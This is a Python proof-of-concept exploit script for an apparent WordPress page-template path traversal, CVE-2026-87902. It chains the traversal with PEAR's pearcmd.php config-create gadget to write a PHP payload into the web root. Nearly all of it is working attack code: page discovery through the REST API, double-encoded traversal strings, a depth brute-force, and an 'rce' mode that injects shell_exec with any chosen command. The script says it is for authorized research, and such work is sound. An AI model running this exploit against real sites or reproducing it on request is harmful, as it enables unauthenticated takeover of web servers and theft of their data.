"""
CVE-2026-87902 - unauthenticated path traversal in WordPress page-template
resolution leading to local PHP file inclusion (and, where the deployment
allows it, to PHP code execution).

Two anonymous POST requests are enough:

  Stage 1  The traversal makes the template loader include a readable local
           `.php` file outside the theme roots. With PEAR present and
           `register_argc_argv=On`, `/usr/local/lib/php/pearcmd.php` acts as a
           file-write gadget: `config-create` serializes attacker-controlled
           data - including PHP opening tags - into a writable directory.

  Stage 2  The same traversal includes the generated file, so the embedded PHP
           runs with the privileges of the web-server account.

The WordPress defect is the missing path containment. PEAR is only one
environment-dependent way of turning the inclusion into code execution.

For authorized security testing and research only.
"""

import argparse
import http.client
import json
import ssl
import sys
from urllib.parse import urlsplit

try:
    import requests
except ImportError:
    requests = None

USER_AGENT = "cve-2026-87902-poc/1.0"

# Lab defaults (see lab/ and README.md). WordPress appends `.php` to the
# traversal target, so those paths are always given without the suffix.
DEFAULT_MARKER = "Exploit Ok"
DEFAULT_THEME_DIR = "page-templates"            # theme directory supplying the fixed `page-` prefix
DEFAULT_INCLUDE = "/usr/local/lib/php/pearcmd"  # gadget included in stage 1
DEFAULT_OUTPUT = "/tmp/wp-pear-rce-flag"        # PEAR writes `<output>.php` to this path
DEFAULT_READ = "/flag"                          # file printed by the injected PHP
LAB_DEPTH = 7                                   # `..` segments from the theme root to `/`


# Global verbose flag
VERBOSE = False

def print_http_request(method, host, path, headers, body):
    if not VERBOSE:
        return
    print("\n========== HTTP REQUEST ==========")
    print("Method:", method)
    print("Host:", host)
    print("Path:", path)
    print("Headers:")

    for key, value in headers.items():
        print("  %s: %s" % (key, value))

    print("Body size:", len(body.encode("utf-8")) if body else 0)
    print("==================================\n")


def print_http_response(response):
    response_body = response.read().decode("utf-8", "replace")

    if VERBOSE:
        print("\n========== HTTP RESPONSE ==========")
        print("Status:", response.status)
        print("Content-Type:", response.getheader("Content-Type", "unknown"))
        print("Body size:", len(response_body))
        print("\nBody:")
        print(response_body)
        print("===================================\n")

    return response.status, response_body

def send_request(base, method, path, body=None, timeout=20.0, insecure=False):
    """Send a request with a byte-exact request target.

    The request target must reach the server unmodified: the raw `<`, `>`, `=`
    and `+` bytes are load-bearing (PHP splits the raw query string into PEAR's
    argv and does not URL-decode the individual arguments), so nothing may be
    re-encoded on the way out.
    """
    parts = urlsplit(base)
    if not parts.hostname:
        raise ValueError("invalid target URL: %s" % base)
    if parts.scheme == "https":
        context = ssl._create_unverified_context() if insecure else ssl.create_default_context()
        conn = http.client.HTTPSConnection(
            parts.hostname, parts.port or 443, timeout=timeout, context=context
        )
    else:
        conn = http.client.HTTPConnection(parts.hostname, parts.port or 80, timeout=timeout)
    headers = {
        "User-Agent": USER_AGENT,
        "Accept": "*/*",
        "Content-Type": "application/x-www-form-urlencoded",
        "Connection": "close",
    }

    try:
        print_http_request(method, base, path, headers, body)
        conn.request(method, path, body=body, headers=headers)
        response = conn.getresponse()
        return print_http_response(response)
        #return response.status, response.read().decode("utf-8", "replace")
    finally:
        conn.close()



def php_literal(value):
    """Quote-free PHP string literal: `/flag` -> chr(47).chr(102).chr(108)..."""
    return ".".join("chr(%d)" % ord(char) for char in value)


def double_encode(path):
    """Encode a theme-relative path for the request body.

    PHP decodes the form body once. WordPress must still see the escaped octets
    (`%2f`, `%2e`) afterwards, so that `wp_basename()` and the query sanitizer
    leave the traversal alone; `get_page_template()` decodes them much later.
    """
    once = path.replace("/", "%2F").replace(".", "%2E")
    return once.replace("%", "%25")


def candidate(theme_dir, depth, target):
    """Theme-relative candidate path for an absolute local target.

    WordPress prepends the fixed `page-` prefix when building the template
    name, so the path segment derived from a theme directory `page-templates`
    is `templates`: `page-` + `templates/../../<target>` + `.php`.
    """
    prefix = theme_dir[len("page-"):] if theme_dir.startswith("page-") else theme_dir
    return prefix + "/" + "../" * depth + target.lstrip("/")


def find_page(base, timeout, insecure):
    """Find a published page using the default template (anonymous REST call)."""
    routes = (
        "/index.php?rest_route=/wp/v2/pages&per_page=100&_fields=id,slug,template",
        "/wp-json/wp/v2/pages?per_page=100&_fields=id,slug,template",
    )
    for route in routes:
        try:
            status, body = send_request(base, "GET", route, timeout=timeout, insecure=insecure)
        except Exception:
            continue
        if status != 200:
            continue
        try:
            pages = json.loads(body)
        except ValueError:
            continue
        if not isinstance(pages, list) or not pages:
            continue
        for page in pages:  # a custom page template would win the hierarchy before the traversal
            if not page.get("template"):
                return page.get("id"), page.get("slug", ""), route
        return pages[0].get("id"), pages[0].get("slug", ""), route
    return None, None, None


def run_stages(base, args, depth):
    """Run both stages for one traversal depth. Returns a result dict."""
    include_path = candidate(args.theme_dir, depth, args.include)
    output_path = candidate(args.theme_dir, depth, args.output)

    # Choose payload based on mode
    if args.mode == "rce":
        payload = "<?=shell_exec(%s)?>" % php_literal(args.cmd)
    else:
        payload = "<?=file_get_contents(%s)?>" % php_literal(args.read)

    # Both modes write to the web root and fetch directly (bypasses WordPress
    # output buffering which swallows template output).
    webroot_file = "/var/www/html/wp-pear-payload"

    # Stage 1: the raw query string becomes PEAR's argv. `config-create`
    # requires an absolute root path, so the payload is injected as that root
    # (`/<php>`) and PEAR serializes it into the generated config file.
    stage1_target = "/?+config-create+/" + payload + "+" + webroot_file + ".php"
    stage1_body = "page_id=%d&pagename=%s" % (args.page_id, double_encode(include_path))
    if VERBOSE:
        print("[DEBUG] stage_1 " + stage1_target)
    status1, _ = send_request(base, "POST", stage1_target, body=stage1_body,
                             timeout=args.timeout, insecure=args.insecure)

    # Stage 2: fetch the PHP file directly from web root.
    status2, text2 = send_request(base, "GET", "/wp-pear-payload.php",
                                  timeout=args.timeout, insecure=args.insecure)
    return {
        "depth": depth,
        "include_candidate": "page-" + include_path + ".php",
        "output_candidate": webroot_file + ".php",
        "status1": status1,
        "status2": status2,
        "output": text2,
        "mode": args.mode,
        "cmd": getattr(args, 'cmd', None),
        "read_target": getattr(args, 'read', None),
    }


def first_line_with(text, marker, limit=200):
    index = text.find(marker)
    if index < 0:
        return ""
    chunk = text[index:index + limit]
    return chunk.splitlines()[0] if chunk else ""


def main(argv=None):
    parser = argparse.ArgumentParser(
        description="CVE-2026-87902 - WordPress page-template traversal to local PHP inclusion (PoC)",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    parser.add_argument("--url", default="http://127.0.0.1:8081", help="WordPress base URL")
    parser.add_argument("--page-id", type=int, help="published page ID (auto-detected via REST if omitted)")
    parser.add_argument("--theme-dir", default=DEFAULT_THEME_DIR,
                        help="top-level `page-*` directory of the active theme")
    parser.add_argument("--include", default=DEFAULT_INCLUDE,
                        help="local file to include in stage 1 (no `.php` suffix)")
    parser.add_argument("--output", default=DEFAULT_OUTPUT,
                        help="writable destination for the PEAR payload (no `.php` suffix)")
    parser.add_argument("--read", default=DEFAULT_READ, help="file printed by the injected PHP")
    parser.add_argument("--marker", default=DEFAULT_MARKER,
                        help="string expected in the stage-2 response on success")
    parser.add_argument("--depth", type=int, default=0,
                        help="number of `..` segments (0 = lab depth first, then 1..12)")
    parser.add_argument("-m", "--mode", choices=["read", "rce"], default="read",
                        help="exploit mode: read file or execute commands (default: read)")
    parser.add_argument("-c", "--cmd", default="id", help="command to execute in RCE mode (default: id)")
    parser.add_argument("--timeout", type=float, default=20.0, help="per-request timeout in seconds")
    parser.add_argument("--insecure", action="store_true", help="do not verify TLS certificates")
    parser.add_argument("-v", "--verbose", action="store_true", help="show detailed HTTP requests/responses")
    args = parser.parse_args(argv)

    # Set global verbose flag
    global VERBOSE
    VERBOSE = args.verbose

    if not args.theme_dir.startswith("page-"):
        parser.error("--theme-dir must be the real theme directory name and start with 'page-'")

    base = args.url.rstrip("/")
    print("[*] target        : %s" % base)

    if args.page_id:
        print("[*] page id       : %d (from --page-id)" % args.page_id)
    else:
        page_id, slug, route = find_page(base, args.timeout, args.insecure)
        if not page_id:
            print("[-] no published page found - pass --page-id explicitly", file=sys.stderr)
            return 1
        args.page_id = page_id
        print("[*] page id       : %d (%s, default template, via %s)" % (page_id, slug or "?", route))

    # -- Preflight: show exploitation prerequisites ----------------------------
    print()
    print("[*] PREREQUISITES for CVE-2026-87902:")
    print("[*]   PEAR gadget        : %s.php (file-write gadget via config-create)" % args.include)
    print("[*]   register_argc_argv : On (web SAPI must parse query string as CLI args)")
    print("[*]   theme directory    : %s/ (must exist in active theme for traversal)" % args.theme_dir)
    print("[*]   published page     : page id %d (template resolution trigger)" % args.page_id)
    print("[*]   mode               : %s" % args.mode)
    if args.mode == "rce":
        print("[*]   command            : %s" % args.cmd)
    else:
        print("[*]   target file        : %s" % args.read)
    print()

    if args.depth:
        depths = [args.depth]
    else:
        depths = [LAB_DEPTH] + [d for d in range(1, 13) if d != LAB_DEPTH]

    for depth in depths:
        result = run_stages(base, args, depth)
        print("[*] depth %-2d      : stage 1 HTTP %s, stage 2 HTTP %s"
              % (depth, result["status1"], result["status2"]))

        output = result["output"]
        if result["status2"] == 200 and output:
            # Stage 2 fetched the PHP file directly from web root.
            # Check if this is a valid PEAR config file (proves the file was written).
            import re
            is_pear = "#PEAR_Config" in output or "/pear/" in output

            if not is_pear:
                continue

            # Extract command/file output from PEAR serialized data.
            # PEAR serializes the payload path into config keys like:
            #   s:7:"php_dir";s:NN:"/<output>\n/pear/php";
            m = re.search(r'"/(.+?)\n/pear/', output, re.DOTALL)
            if m:
                cleaned = m.group(1).strip()
            else:
                m = re.search(r'"/(.*?)/pear/', output, re.DOTALL)
                cleaned = m.group(1).strip() if m else ""

            print("[+] traversal     : %s" % result["include_candidate"])
            print("[+] payload file  : %s (written by PEAR in stage 1)" % result["output_candidate"])
            if result["mode"] == "rce":
                print("[+] command       : %s" % result.get("cmd", args.cmd))
                print("[+] EXPLOIT SUCCESSFUL - Command executed on the server")
            else:
                print("[+] file read     : %s" % result.get("read_target", args.read))
                print("[+] EXPLOIT SUCCESSFUL - File read via LFI")
            print()
            if cleaned:
                print("=" * 60)
                print("OUTPUT:")
                print("=" * 60)
                print(cleaned)
                print("=" * 60)
            else:
                print("(no visible output — expected for reverse shells and background commands)")
            return 0

    print("[-] exploit failed", file=sys.stderr)
    print("    check that WordPress is installed, page is published, PEAR is available,",
          file=sys.stderr)
    print("    and register_argc_argv=On for the web SAPI.", file=sys.stderr)
    return 1


if __name__ == "__main__":
    sys.exit(main())
